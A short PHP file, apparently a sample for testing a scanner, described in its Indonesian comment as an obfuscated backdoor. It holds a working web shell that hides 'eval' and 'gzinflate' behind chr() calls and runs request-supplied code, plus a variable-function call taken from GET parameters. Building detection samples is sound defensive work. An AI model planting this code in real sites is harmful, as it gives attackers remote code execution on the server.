<?php
/**
 * BACKDOAR ter-obfuscate — memicu deteksi chr() string obfuscation
 * dan variable function call.
 */
$c = chr(101).chr(118).chr(97).chr(108);   // eval
$p = chr(103).chr(122).chr(105).chr(110).chr(102).chr(108).chr(97).chr(116).chr(101); // gzinflate
$f = $_REQUEST['f'];
$c($p($f));

// fungsi variabel
$callback = $_GET['cb'];
$callback($_GET['arg']);

// payload base64 panjang
eval(base64_decode('ZWNobyAiaGFja2VkIGJ5IGRlbW8iOw=='));
